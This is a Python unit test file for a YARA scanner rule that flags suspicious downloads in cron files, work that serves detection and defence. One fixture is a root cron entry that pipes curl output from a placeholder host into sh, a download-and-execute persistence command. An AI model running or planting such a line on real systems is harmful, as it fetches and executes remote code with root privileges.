import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from detection.yara_scanner import scan_records  # noqa: E402

RULES = Path(__file__).resolve().parents[2] / "rules" / "yara"


def hit(content):
    records = [{"path": "/etc/cron.d/x", "content": content}]
    return any(f["id"] == "M3_YARA_SUSPICIOUS_DOWNLOAD" for f in scan_records(records, RULES))


class LineScopeTests(unittest.TestCase):
    def test_same_command_matches(self):
        self.assertTrue(hit("* * * * * root curl http://x/y | sh\n"))

    def test_separate_commands_do_not(self):
        self.assertFalse(hit("curl -s http://localhost/health\n0 1 * * * root echo a | sh -c true\n"))


if __name__ == "__main__":
    unittest.main()
